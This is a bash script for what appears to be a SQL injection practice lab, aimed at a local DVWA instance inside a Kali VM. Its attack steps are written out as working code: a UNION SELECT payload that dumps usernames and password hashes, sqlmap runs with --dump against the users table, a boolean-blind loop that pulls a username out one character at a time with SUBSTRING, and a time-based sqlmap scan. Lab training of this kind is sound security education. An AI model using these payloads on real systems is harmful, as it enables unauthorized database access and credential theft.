#!/bin/bash
# SQL injection lab - runs INSIDE the Kali Lima VM.
# Target: DVWA (the vulnerable app shipped on Metasploitable) at http://127.0.0.1/dvwa
# Usage from macOS:  limactl shell kali bash -s < scripts/executar_testes.sh
set -uo pipefail

BASE="http://127.0.0.1/dvwa"
JAR=/tmp/dvwa-cookies.txt
SQLI="$BASE/vulnerabilities/sqli/"
BLIND="$BASE/vulnerabilities/sqli_blind/"

hr() { printf '\n===== %s =====\n' "$1"; }

# ---------------------------------------------------------------- login ----
hr "PREPARACAO: login DVWA e nivel de seguranca low"
rm -f "$JAR"
HTML=$(curl -s -c "$JAR" "$BASE/login.php")
TOKEN=$(printf '%s' "$HTML" | sed -nE "s/.*name='user_token' value='([^']+)'.*/\1/p" | head -1)
curl -s -b "$JAR" -c "$JAR" -X POST \
  --data-urlencode 'username=admin' \
  --data-urlencode 'password=password' \
  --data-urlencode 'Login=Login' \
  --data-urlencode "user_token=$TOKEN" \
  "$BASE/login.php" -o /tmp/dvwa-login.html
printf '127.0.0.1\tFALSE\t/\tFALSE\t0\tsecurity\tlow\n' >> "$JAR"
curl -s -b "$JAR" "$BASE/index.php" | grep -q 'Welcome' \
  && echo "Login OK (admin/password), security=low" \
  || echo "AVISO: verificar login"

# ------------------------------------------------- attempt 1: UNION --------
hr "TENTATIVA 1 - UNION-based (dump manual de credenciais)"
PAYLOAD="1' UNION SELECT user,password FROM users-- -"
echo "Parametro: id=$PAYLOAD"
curl -s -b "$JAR" -G \
  --data-urlencode "id=$PAYLOAD" \
  --data-urlencode 'Submit=Submit' \
  "$SQLI" -o /tmp/sqli-union.html
python3 - <<'PY'
import re, html
data = open('/tmp/sqli-union.html', encoding='utf-8', errors='replace').read()
blocks = re.findall(r'<pre>(.*?)</pre>', data, re.S)
if not blocks:
    print("Nenhum bloqueio <pre> retornado (possivel bloqueio/filtro).")
for i, b in enumerate(blocks, 1):
    txt = html.unescape(re.sub(r'<br\s*/?>', ' | ', b))
    print(f"  linha {i}: {txt}")
PY

# ------------------------------------------- attempt 2: sqlmap.dump --------
hr "TENTATIVA 2 - sqlmap (enumeracao automatica e dump da tabela users)"
SESSID=$(awk '$6=="PHPSESSID" {print $7}' "$JAR" | tail -1)
echo "Cookie: PHPSESSID=$SESSID; security=low"
sqlmap -u "$SQLI?id=1&Submit=Submit" \
  --cookie="PHPSESSID=$SESSID; security=low" \
  --dump -D dvwa -T users \
  --disable-coloring --batch --flush-session 2>&1 \
  | grep -vE '^\[.*(INFO|WARNING)\] *$' \
  | tail -120

# -------------------------------------- attempt 3: blind boolean ----------
hr "TENTATIVA 3 - Boolean-based blind (extracao caracter a caracter)"
echo "Prova de conceito: id=1' AND 1=1-- - (true) vs 1' AND 1=2-- - (false)"
for cond in '1=1' '1=2'; do
  R=$(curl -s -b "$JAR" -G \
        --data-urlencode "id=1' AND $cond-- -" \
        --data-urlencode 'Submit=Submit' "$BLIND")
  if printf '%s' "$R" | grep -q 'exists in the database'; then
    echo "  AND $cond  => TRUE  (User ID exists in the database.)"
  else
    echo "  AND $cond  => FALSE (User ID is MISSING from the database.)"
  fi
done

echo "Extraindo o primeiro username com SUBSTRING():"
RESULT=""
CHARSET="abcdefghijklmnopqrstuvwxyz0123456789"
for pos in 1 2 3 4 5 6 7 8; do
  FOUND=""
  for c in $(printf '%s' "$CHARSET" | fold -w1); do
    P="1' AND SUBSTRING((SELECT user FROM users LIMIT 1),$pos,1)='$c'-- -"
    R=$(curl -s -b "$JAR" -G \
          --data-urlencode "id=$P" \
          --data-urlencode 'Submit=Submit' "$BLIND")
    if printf '%s' "$R" | grep -q 'exists in the database'; then
      FOUND="$c"
      break
    fi
  done
  [ -z "$FOUND" ] && break
  RESULT="$RESULT$FOUND"
  echo "  posicao $pos = '$FOUND'  =>  $RESULT"
done
echo "Username extraido: $RESULT"

# --------------------------------------------- bonus: time-based ----------
hr "BONUS - Time-based blind (sqlmap --technique=T)"
sqlmap -u "$BLIND?id=1&Submit=Submit" \
  --cookie="PHPSESSID=$SESSID; security=low" \
  --technique=T --batch --disable-coloring --flush-session 2>&1 \
  | grep -iE 'is vulnerable|parameter.*vulnerable|DBMS|heuristic|tested|sleep' \
  | head -20

hr "FIM DOS TESTES"
